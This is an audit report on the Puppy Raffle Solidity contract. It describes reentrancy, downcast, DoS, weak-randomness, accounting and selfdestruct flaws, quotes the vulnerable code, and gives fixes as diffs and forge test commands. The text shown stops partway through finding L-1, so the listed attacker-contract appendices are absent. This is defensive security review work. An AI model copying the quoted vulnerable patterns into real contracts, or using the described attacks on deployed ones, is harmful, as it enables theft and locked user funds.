# Puppy Raffle Security Review

**Version 1.0**
**D-fied**
_July 8, 2026_

Prepared by: [D-fied](https://github.com/derrek-b/audit_reports)
Lead Security Researcher: Derrek Brack

---

# Table of Contents

- [Puppy Raffle Security Review](#puppy-raffle-security-review)
- [Table of Contents](#table-of-contents)
- [Protocol Summary](#protocol-summary)
- [Disclaimer](#disclaimer)
- [Risk Classification](#risk-classification)
- [Audit Details](#audit-details)
  - [Scope](#scope)
  - [Roles](#roles)
- [Executive Summary](#executive-summary)
  - [Issues found](#issues-found)
- [Findings](#findings)
  - [High](#high)
    - [\[H-1\] `PuppyRaffle::refund(uint256)` transfers funds back to user before removing them from `PuppyRaffle::players` allowing an attacker to drain all the funds from `PuppyRaffle` via a reentrant attack](#h-1-puppyrafflerefunduint256-transfers-funds-back-to-user-before-removing-them-from-puppyraffleplayers-allowing-an-attacker-to-drain-all-the-funds-from-puppyraffle-via-a-reentrant-attack)
    - [\[H-2\] `PuppyRaffle::totalFees` is stored as a `uint64`; if the fees to be collected during a winner selection are greater than 2^64-1 wei (approximately 18.44 ETH) then the down casting from `uint256` to `uint64` in `PuppyRaffle::selectWinner()` will lose value and brick the `PuppyRaffle::withdrawFees()` functionality](#h-2-puppyraffletotalfees-is-stored-as-a-uint64-if-the-fees-to-be-collected-during-a-winner-selection-are-greater-than-264-1-wei-approximately-1844-eth-then-the-down-casting-from-uint256-to-uint64-in-puppyraffleselectwinner-will-lose-value-and-brick-the-puppyrafflewithdrawfees-functionality)
    - [\[H-3\] `PuppyRaffle::enterRaffle(address\[\])` uses an unbounded `for` loop to enforce the 'duplicate entrants are not allowed' rule resulting in significantly different user gas fees and allowing for a DoS attack vector.](#h-3-puppyraffleenterraffleaddress-uses-an-unbounded-for-loop-to-enforce-the-duplicate-entrants-are-not-allowed-rule-resulting-in-significantly-different-user-gas-fees-and-allowing-for-a-dos-attack-vector)
    - [\[H-4\] `PuppyRaffle::selectWinner()` tries to select a winner by generating randomness using on-chain data which can be manipulated to generate favorable results for an attacker.](#h-4-puppyraffleselectwinner-tries-to-select-a-winner-by-generating-randomness-using-on-chain-data-which-can-be-manipulated-to-generate-favorable-results-for-an-attacker)
    - [\[H-5\] `PuppyRaffle::selectWinner()` uses players.length to determine the amount of fees collected and if there are enough players to close the raffle; an attacker can brick the contract with refunds and raffles can be completed with less than the required 4 players.](#h-5-puppyraffleselectwinner-uses-playerslength-to-determine-the-amount-of-fees-collected-and-if-there-are-enough-players-to-close-the-raffle-an-attacker-can-brick-the-contract-with-refunds-and-raffles-can-be-completed-with-less-than-the-required-4-players)
    - [\[H-6\] `PuppyRaffle::withdrawFees()` relies on a check against the contract's balance; an attacker can force a deposit via `selfdestruct()` bricking the withdraw functionality.](#h-6-puppyrafflewithdrawfees-relies-on-a-check-against-the-contracts-balance-an-attacker-can-force-a-deposit-via-selfdestruct-bricking-the-withdraw-functionality)
  - [Medium](#medium)
    - [\[M-1\] Making external calls concedes execution control to outside actors; smart-contracts can revert winner selection if they don't have proper `receive()` or `fallback()` methods.](#m-1-making-external-calls-concedes-execution-control-to-outside-actors-smart-contracts-can-revert-winner-selection-if-they-dont-have-proper-receive-or-fallback-methods)
  - [Low](#low)
    - [\[L-1\] Raffle entry allows for `address(0)` entry, refunds intentionally set array items to `address(0)`, and winner selection doesn't check for `address(0)`; winner selection will revert on NFT minting if `address(0)` is the address associated with the winning index](#l-1-raffle-entry-allows-for-address0-entry-refunds-intentionally-set-array-items-to-address0-and-winner-selection-doesnt-check-for-address0-winner-selection-will-revert-on-nft-minting-if-address0-is-the-address-associated-with-the-winning-index)
    - [\[L-2\] `PuppyRaffle::getActivePlayerIndex(address)` returns 0 when the player address is not in the `PuppyRaffle::players` array; index 0 is a valid index so it's not possible to tell if a user is really active when 0 is returned.](#l-2-puppyrafflegetactiveplayerindexaddress-returns-0-when-the-player-address-is-not-in-the-puppyraffleplayers-array-index-0-is-a-valid-index-so-its-not-possible-to-tell-if-a-user-is-really-active-when-0-is-returned)
    - [\[L-3\] Randomness of rarity selection in `PuppyRaffle::selectWinner()` is built on on-chain metrics like winner selection; rarity selection can be manipulated in the same way as winner selection](#l-3-randomness-of-rarity-selection-in-puppyraffleselectwinner-is-built-on-on-chain-metrics-like-winner-selection-rarity-selection-can-be-manipulated-in-the-same-way-as-winner-selection)
  - [Gas](#gas)
    - [\[G-1\] `PuppyRaffle::raffleDuration` never changes but is not marked as `immutable`; gas costs are higher for storage variables.](#g-1-puppyraffleraffleduration-never-changes-but-is-not-marked-as-immutable-gas-costs-are-higher-for-storage-variables)
    - [\[G-2\] NFT image URIs are constants but not marked as such; gas costs are higher for storage variables.](#g-2-nft-image-uris-are-constants-but-not-marked-as-such-gas-costs-are-higher-for-storage-variables)
    - [\[G-3\] `PuppyRaffle::enterRaffle(address\[\])`, `PuppyRaffle::getActivePlayerIndex(address)`, and `PuppyRaffle::_isActivePlayer()` use expensive `For` loops without caching.](#g-3-puppyraffleenterraffleaddress-puppyrafflegetactiveplayerindexaddress-and-puppyraffle_isactiveplayer-use-expensive-for-loops-without-caching)
    - [\[G-4\] Functions declared `public` aren't used locally so should be declared `external`](#g-4-functions-declared-public-arent-used-locally-so-should-be-declared-external)
    - [\[G-5\] `PuppyRaffle::enterRaffle(address\[\])` emits the `PuppyRaffle::RaffleEnter(address\[\])` event even when the `newPlayers` array is empty; costing extra gas for no reason.](#g-5-puppyraffleenterraffleaddress-emits-the-puppyraffleraffleenteraddress-event-even-when-the-newplayers-array-is-empty-costing-extra-gas-for-no-reason)
  - [Informational](#informational)
    - [\[I-1\] Unspecific Solidity Pragma](#i-1-unspecific-solidity-pragma)
    - [\[I-2\] Missing `address(0)` check allows for fee withdraw to dead address](#i-2-missing-address0-check-allows-for-fee-withdraw-to-dead-address)
    - [\[I-3\] `PuppyRaffle::selectWinner()` doesn't follow CEI best practices](#i-3-puppyraffleselectwinner-doesnt-follow-cei-best-practices)
    - [\[I-4\] `PuppyRaffle::selectWinner()` doesn't follow Magic Number best practices](#i-4-puppyraffleselectwinner-doesnt-follow-magic-number-best-practices)
    - [\[I-5\] Unused internal function](#i-5-unused-internal-function)
    - [\[I-6\] Missing events and no indexed values for existing events](#i-6-missing-events-and-no-indexed-values-for-existing-events)
    - [\[I-7\] Better naming conventions would make contract more readable](#i-7-better-naming-conventions-would-make-contract-more-readable)
- [Additional Comments](#additional-comments)
- [Appendix A: Proof-of-Concept Test Files](#appendix-a-proof-of-concept-test-files)
  - [A.1 Attacker Contract — `src/ReentrantAttacker.sol`](#a1-attacker-contract--srcreentrantattackersol)
  - [A.2 Test File — `test/TestReentrantAttack.t.sol`](#a2-test-file--testtestreentrantattacktsol)
  - [A.3 Test File — `test/TestDownCastAttack.t.sol`](#a3-test-file--testtestdowncastattacktsol)
  - [A.4 Test File — `test/TestDoSAttack.t.sol`](#a4-test-file--testtestdosattacktsol)
  - [A.5 Test File — `test/TestWeakRandomnessAttacks.t.sol`](#a5-test-file--testtestweakrandomnessattackstsol)
  - [A.6 Test File — `test/TestPlayersLengthAttack.t.sol`](#a6-test-file--testtestplayerslengthattacktsol)
  - [A.7 Test File — `test/TestSelfDestructAttack.t.sol`](#a7-test-file--testtestselfdestructattacktsol)
  - [A.8 Test File — `test/TestSmartContractRevert.t.sol`](#a8-test-file--testtestsmartcontractreverttsol)
  - [A.9 Test File — `test/TestZeroAddressIssue.t.sol`](#a9-test-file--testtestzeroaddressissuetsol)
  - [A.10 Test File — `test/TestZeroReturn.t.sol`](#a10-test-file--testtestzeroreturntsol)
  - [A.11 Test File — `test/TestGasCosts.t.sol`](#a11-test-file--testtestgascoststsol)

# Protocol Summary

Puppy Raffle is a ETH and NFT raffle protocol. Players pay a fixed entrance fee to join a raffle. After a period of time has passed (duration), winner selection can be triggered: a random winner is chosen from the players, awarded 80% of the collected entrance fees as a prize, and minted a "Puppy" ERC-721 NFT whose rarity (common, rare, or legendary) is also randomly determined. The remaining 20% of each pool accrues as protocol fees, which can be withdrawn to a designated fee address. Players can request a refund of their entrance fee, and the protocol owner can update the fee address.

# Disclaimer

The D-fied team makes all effort to find as many vulnerabilities in the code in the given time period, but holds no responsibilities for the findings provided in this document. A security audit by the team is not an endorsement of the underlying business or product. The audit was time-boxed and the review of the code was solely on the security aspects of the Solidity implementation of the contracts.

# Risk Classification

|            |        | Impact |        |     |
| ---------- | ------ | ------ | ------ | --- |
|            |        | High   | Medium | Low |
|            | High   | H      | H/M    | M   |
| Likelihood | Medium | H/M    | M      | M/L |
|            | Low    | M      | M/L    | L   |

We use the **[CodeHawks](https://docs.codehawks.com/hawks-auditors/how-to-evaluate-a-finding-severity)** severity matrix to determine severity. See the documentation for more details.

# Audit Details
**Repo**

[https://github.com/Cyfrin/4-puppy-raffle-audit](https://github.com/Cyfrin/4-puppy-raffle-audit)

**Commit Hash**

`2a47715b30cf11ca82db148704e67652ad679cd8`

## Scope
```
./src/
#-- PuppyRaffle.sol
```

## Roles
- Owner: Deployer of the protocol, has the power to change the wallet address to which fees are sent through the changeFeeAddress function.
- Player: Participant of the raffle, has the power to enter the raffle with the enterRaffle function and refund value through refund function.

# Executive Summary
D-fied conducted a security review of the Puppy Raffle protocol — a single-contract Solidity raffle in which players pay an entrance fee to compete for a prize pool and a Puppy NFT. The review covered `src/PuppyRaffle.sol` at commit `2a47715b30cf11ca82db148704e67652ad679cd8`.

The review identified **22 findings: 6 High, 1 Medium, 3 Low, 5 Gas optimizations, and 7 Informational**. The High-severity issues center on two systemic weaknesses. First, unsafe fund and accounting flows: a reentrancy in `refund` that can drain the entire contract balance (H-1), a `uint64` downcast/overflow that permanently bricks fee withdrawal (H-2), and reliance on `players.length` and raw contract balance for accounting that lets an attacker force the raffle into insolvency (H-5) or block fee withdrawal via `selfdestruct` (H-6). Second, predictable, manipulable randomness: both winner and NFT-rarity selection derive from on-chain values an attacker can grind or influence (H-4, L-3). An unbounded duplicate-check loop additionally enables a griefing/denial-of-service on entry (H-3), and the push-payment pattern in winner selection lets a malicious or non-payable contract player block settlement (M-1).

**Recommendation:** The High-severity findings are individually sufficient to result in loss of funds, permanently locked fees, or a bricked raffle, and should be addressed before any deployment. In particular: adopt checks-effects-interactions with pull-over-push payments, replace the on-chain randomness with a verifiable source (e.g., Chainlink VRF), track active players and collected fees independently of `players.length` and contract balance, and store fees in a `uint256`. D-fied recommends a re-audit after remediation.

## Issues found
| Severity | Number of findings |
| -------- | :----------------: |
| High     | 6                  |
| Medium   | 1                  |
| Low      | 3                  |
| Gas      | 5                  |
| Info     | 7                  |
| TOTAL    | 22                 |

# Findings
## High

### [H-1] `PuppyRaffle::refund(uint256)` transfers funds back to user before removing them from `PuppyRaffle::players` allowing an attacker to drain all the funds from `PuppyRaffle` via a reentrant attack

**Description:** `PuppyRaffle::refund(uint256)` doesn't follow the smart-contract standard workflow of checks, effects, interactions. It refunds a player (interaction) before removing them from `PuppyRaffle::players` and emitting the event (effects). This allows an attacker to 'reenter' the function for another refund by using a smart-contract as a player and implementing a `receive()` function. By recursively calling for a refund inside the `receive()` function the attacker can drain the entire balance of the `PuppyRaffle` contract.

```solidity
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

    payable(msg.sender).sendValue(entranceFee);

    players[playerIndex] = address(0);
    emit RaffleRefunded(playerAddress);
}
```

**Impact:** All of the funds can be drained from the `PuppyRaffle` contract at anytime by an attacker.

**Proof of Concept:** See the attacker contract in [Appendix A.1](#a1-attacker-contract--srcreentrantattackersol) and the test in [Appendix A.2](#a2-test-file--testtestreentrantattacktsol). Then run:
```
forge test --mt test_reentrant_attack
```

**Recommended Mitigation:** Refactor `PuppyRaffle::refund(uint256)` to remove player from `PuppyRaffle::players` and emit event before refunding their entrance fee.

```diff
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+       players[playerIndex] = address(0);
+       emit RaffleRefunded(playerAddress);

        payable(msg.sender).sendValue(entranceFee);

-       players[playerIndex] = address(0);
-       emit RaffleRefunded(playerAddress);
    }
```

### [H-2] `PuppyRaffle::totalFees` is stored as a `uint64`; if the fees to be collected during a winner selection are greater than 2^64-1 wei (approximately 18.44 ETH) then the down casting from `uint256` to `uint64` in `PuppyRaffle::selectWinner()` will lose value and brick the `PuppyRaffle::withdrawFees()` functionality

**Description:** When type casting down from a `uint256` to a `uint64` any value above the `uint64` max (2^64 - 1) will be lost during the conversion. If the fees to be collected during winner selection are greater than 2^64 - 1 wei, any value over 2^64 - 1 wei will be lost in the conversion. This results in the contract's actual balance after distributing winnings being greater than `PuppyRaffle::totalFees` regardless of whether or not there are active players, so when `PuppyRaffle::withdrawFees()` is called it will revert every time because `address(this).balance == uint256(totalFees)` will never evaluate to true.

At 20% of the total amount collected, the total fees will cross the 2^64 - 1 threshold at approximately 92.2 ETH. If the raffle ever has 93+ players (assuming the 1 ETH entrance fee from the deploy script) the contract will no longer have fee withdraw functionality.

```solidity
    // We do some storage packing to save gas
    address public feeAddress;
    uint64 public totalFees = 0;

    // mappings to keep track of token traits
    mapping(uint256 => uint256) public tokenIdToRarity;
```

```solidity
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        ...
    }
```

```solidity
    function withdrawFees() external {
        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

NOTE: there is also an overflow issue with the `totalFees = totalFees + uint64(fee);` line. Implementing the recommended fix below for the down casting bug will address this issue as well.

**Impact:** Fees withdraw will fail indefinitely if the fees to be collected during winner selection ever exceed 2^64 - 1 wei.

**Proof of Concept:** See the full test file in [Appendix A.3](#a3-test-file--testtestdowncastattacktsol). Then run:
```
forge test --mp TestDownCastAttack
```

**Recommended Mitigation:** Change `PuppyRaffle::totalFees` to a `uint256`

```diff
    // We do some storage packing to save gas
    address public feeAddress;
+   uint256 public totalFees = 0;
-   uint64 public totalFees = 0;
```

```diff
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
+       totalFees = totalFees + fee;
-       totalFees = totalFees + uint64(fee);

        ...
    }
```

```diff
    function withdrawFees() external {
+       require(address(this).balance == totalFees, "PuppyRaffle: There are currently players active!");
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

NOTE: an optional recommendation for the overflow bug noted above would be to use a newer version of solidity (0.8.0+), or if both the solidity version and uint64 are hardlines, SafeMath from Open Zeppelin is a strong recommendation to prevent overflow.

### [H-3] `PuppyRaffle::enterRaffle(address[])` uses an unbounded `for` loop to enforce the 'duplicate entrants are not allowed' rule resulting in significantly different user gas fees and allowing for a DoS attack vector.

**Description:** Unbounded `for` loops get more and more expensive as the number of loop iterations grows. User 100 will pay significantly more gas to enter the raffle than user 10. At some point the maximum transaction gas limit will be hit and new calls to `PuppyRaffle::enterRaffle(address[])` will all revert denying service to new entrants.

Ethereum Mainnet per transaction gas limit is approximately 16.77M (EIP-7825)

```solidity
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
        }

        // Check for duplicates
        for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
        emit RaffleEnter(newPlayers);
    }
```

NOTE: this loop will also fail if there are 2 players that request a refund. It will fail on address(0) != address(0) as it loops through the players array.

**Impact:** Raffle fairness is questionable when user 100 pays significantly more for entry than user 10, and new entrants may be denied entry if gas fees reach the network maximum transaction limit.

An attacker could inflate the amount of users to keep others from entering; at the deploy script's entrance fee of 1 ETH this would be expensive but still possible. Deployments with lower fees increase the probability/ease of attack.

**Proof of Concept:** See the full test file in [Appendix A.4](#a4-test-file--testtestdosattacktsol). Then run:
```
forge test --mp TestDoSAttack.t.sol -vv
```

**NOTE** if the test fails try adding the following to foundry.toml to enforce the per tx gas limit:
```
[profile.default]
# Sets the block gas limit for tests and scripts.
# To enforce the EIP-7825 per-transaction cap, set this to 16777216.
gas_limit = 16777216
```

**Recommended Mitigation:**

1. Consider not preventing duplicate addresses. A user can create any number of addresses to enter themselves multiple times anyways, so preventing duplicate addresses doesn't prevent a user from multiple entries.
2. Use a mapping to prevent duplicate addresses during raffle entry

    ```diff
        address[] public players;
    +   uint256 public raffleId = 1;
    +   mapping(address => uint256) public addressToRaffleId;
        uint256 public raffleDuration;
        uint256 public raffleStartTime;
        address public previousWinner;
    ```
    ```diff
        function enterRaffle(address[] memory newPlayers) public payable {
            require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
            for (uint256 i = 0; i < newPlayers.length; i++) {
    +           require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
                players.push(newPlayers[i]);
    +           addressToRaffleId[newPlayers[i]] = raffleId;
            }

    -       // Check for duplicates
    -       for (uint256 i = 0; i < players.length - 1; i++) {
    -           for (uint256 j = i + 1; j < players.length; j++) {
    -               require(players[i] != players[j], "PuppyRaffle: Duplicate player");
    -           }
    -       }
            emit RaffleEnter(newPlayers);
        }
    ```

    Refactor `PuppyRaffle::selectWinner()` for mapping

    ```diff
        function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
    +   raffleId++;
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
    ```

### [H-4] `PuppyRaffle::selectWinner()` tries to select a winner by generating randomness using on-chain data which can be manipulated to generate favorable results for an attacker.

**Description:** When selecting a random winner `PuppyRaffle::selectWinner()` uses a hash of the `msg.sender`, `block.timestamp`, and `block.difficulty/prevrandao` to generate a 'random' number for determining the index of the raffle winner. Attackers have several ways to attack and exploit this way of generating randomness. E.g. a node can delay transaction execution to manipulate block.timestamp, an attacker can predict the difficulty/prevrandao 'to a limited extent' ([EIP-4399](https://eips.ethereum.org/EIPS/eip-4399#predictability)), or an attacker can generate addresses until they get a favorable result.

```solidity
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        ...
    }
```

**Impact:** The raffle winner selection can be manipulated to favor an attacker or to request refund when they know they are not the winner.

**Proof of Concept:** See the full test file in [Appendix A.5](#a5-test-file--testtestweakrandomnessattackstsol). Then run:
```
forge test --mp TestWeakRandomnessAttacks.t.sol -vv
```

**Recommended Mitigation:** Use Chainlink's VRF or some other third-party/off-chain randomness generator

- [Chainlink VRF](https://docs.chain.link/vrf)
- [Pyth Entropy](https://docs.pyth.network/entropy)

### [H-5] `PuppyRaffle::selectWinner()` uses players.length to determine the amount of fees collected and if there are enough players to close the raffle; an attacker can brick the contract with refunds and raffles can be completed with less than the required 4 players.

**Description:** `PuppyRaffle` doesn't track active players or collected fees independently; it uses players.length. When a player requests a refund players.length doesn't change, so the actual active players and fees collected for winnings calculations can drift. E.g. if 4 players enter and then 1 requests a refund, the contract will still act as if there are 4 active players and a balance of 4 entrance fees when there are only 3. At best the winner selection will revert (a balance of 3 ETH when the contract expects 4 will revert for a lack of funds); at worst an attacker can brick the contract by entering and requesting refunds enough times that the contract tries sending more ETH than it has preventing winner selection.

```solidity
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        ...
    }
```

**Impact:** An attacker can prevent winner selection by growing the players array to the point where the calculated `prizePool` is more than the contract's balance.

**Proof of Concept:** See the full test file in [Appendix A.6](#a6-test-file--testtestplayerslengthattacktsol). Then run:
```
forge test --mp TestPlayersLengthAttack.t.sol
```

**Recommended Mitigation:** Track active players independently
```diff
    address[] public players;
+   uint256 activePlayers;
    uint256 public raffleDuration;
```

```diff
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
+       activePlayers += newPlayers.length;
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
        }

        ...
    }
```

Refund function **after** H-1 fix
```diff
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

        players[playerIndex] = address(0);
+       activePlayers--;

        payable(msg.sender).sendValue(entranceFee);

        emit RaffleRefunded(playerAddress);
    }
```

```diff
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
+       require(activePlayers >= 4, "PuppyRaffle: Need at least 4 players");
-       require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
+       uint256 totalAmountCollected = activePlayers * entranceFee;
-       uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        uint256 tokenId = totalSupply();

        // We use a different RNG calculate from the winnerIndex to determine rarity
        uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

        delete players;
+       activePlayers = 0;
        raffleStartTime = block.timestamp;
        previousWinner = winner;
        (bool success,) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
    }
```

Optional but recommended
```diff
    function withdrawFees() external {
+        require(activePlayers == 0, "PuppyRaffle: There are currently players active!");
-        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

### [H-6] `PuppyRaffle::withdrawFees()` relies on a check against the contract's balance; an attacker can force a deposit via `selfdestruct()` bricking the withdraw functionality.

**Description:** `selfdestruct()` is a solidity function that when executed transfers all of the ETH balance of a contract into the provided address regardless of whether or not the receiving address implements a `receive()` or `fallback()` function. By using the contract's balance as verification of the fees collected to be withdrawn, the `PuppyRaffle` contract opens up the self-destruct attack vector.

```solidity
    function withdrawFees() external {
        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

Additionally, by using the contract's balance instead of trusting the fee collection tracking, it may be difficult to ever withdraw fees. The contract starts a new raffle immediately upon completion of the current raffle and a user can immediately enter the new raffle, increasing the contract's balance. Once the balance != totalFees the withdraw functionality is locked. The only window to withdraw funds is between winner selection/new raffle initialization and the first player entry into the new raffle; this could be a window of only a few milliseconds.

**Impact:** `PuppyRaffle::withdrawFees()` functionality can be compromised preventing collection of all collected fees

**Proof of Concept:** See the full test file in [Appendix A.7](#a7-test-file--testtestselfdestructattacktsol). Then run:
```
forge test --mt test_self_destruct_attack
```

**Recommended Mitigation:** The recommended mitigation as the code is currently written would be to test against active players instead of the contract's balance

```diff
    function withdrawFees() external {
+       if(players.length == 0) {
+           require(address(this).balance >= uint256(totalFees), "PuppyRaffle: There are insufficient funds for withdraw!");
-           require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
            uint256 feesToWithdraw = totalFees;
            totalFees = 0;
            (bool success,) = feeAddress.call{value: feesToWithdraw}("");
            require(success, "PuppyRaffle: Failed to withdraw fees");
+       } else {
+           revert("PuppyRaffle: There are currently players active!");
+       }
    }
```

Optionally, after implementing the recommendation in `H-5` the following refactor would keep the check against withdrawing active player deposits in place without locking funds. This assumes `H-2` was implemented and `PuppyRaffle::totalFees` is a uint256.

```diff
    function withdrawFees() external {
+       uint256 playersBalance = activePlayers * entranceFee;
+       uint256 expectedBalance = playersBalance + totalFees;
+       require(address(this).balance >= expectedBalance, "PuppyRaffle: There are insufficient funds for withdraw!");
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

## Medium

### [M-1] Making external calls concedes execution control to outside actors; smart-contracts can revert winner selection if they don't have proper `receive()` or `fallback()` methods.

**Description:** `PuppyRaffle::selectWinner()` makes an external call to distribute winnings; a smart-contract can revert making winner selection difficult. A single smart-contract player might not be an issue, but as the number increases the gas costs of every failed winner selection transaction can add up fast.

```solidity
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

**Impact:** Gas costs are wasted on every reverted transaction, smart-contract players reverting winner selection can get expensive.

**Proof of Concept:** See the full test file in [Appendix A.8](#a8-test-file--testtestsmartcontractreverttsol). Then run:
```
forge test --mt test_smart_contract_revert
```

**Recommended Mitigation:** Make winners withdraw their own winnings

```diff
    uint256 public raffleStartTime;
    address public previousWinner;
+   mapping(address => uint256) public addressToWinnings;
+   event WinningsWithdraw(address indexed winner);

    // We do some storage packing to save gas
    address public feeAddress;
```

```diff
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   addressToWinnings[winner] = prizePool;
-   (bool success,) = winner.call{value: prizePool}("");
-   require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

```diff
+   // New function to withdraw winnings
+   function withdrawWinnings() external {
+       require(addressToWinnings[msg.sender] > 0, "PuppyRaffle: No winnings to claim");
+       uint256 amount = addressToWinnings[msg.sender];
+       addressToWinnings[msg.sender] = 0;
+       emit WinningsWithdraw(msg.sender);
+       (bool success, ) = payable(msg.sender).call{ value: amount }("");
+       require(success, "PuppyRaffle: Failed to withdraw winnings");
+   }
```

## Low

### [L-1] Raffle entry allows for `address(0)` entry, refunds intentionally set array items to `address(0)`, and winner selection doesn't check for `address(0)`; winner selection will revert on NFT minting if `address(0)` is the address associated with the winning index

**Description:** `address(0)` is a dead address and not a legitimate user address. Open Zeppelin's contract explicitly prevents minting to `address(0)` (see ERC721 contract line 334). By allowing `address(0)` as a valid entry and setting refunded player entries to the same, but not testing against it during winner selection, `PuppyRaffle::selectWinner()` will fail any time the selected winner index points to `address(0)`. Funds aren't at risk and gas fees, especially if deployed on Ethereum Mainnet, make it cost prohibitive to stack the raffle with `address(0)` entries, but a handful of honest users could cause the winner selection to fail once, if not several, times, wasting gas for each reverted transaction.

```solidity
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;

        ...
```

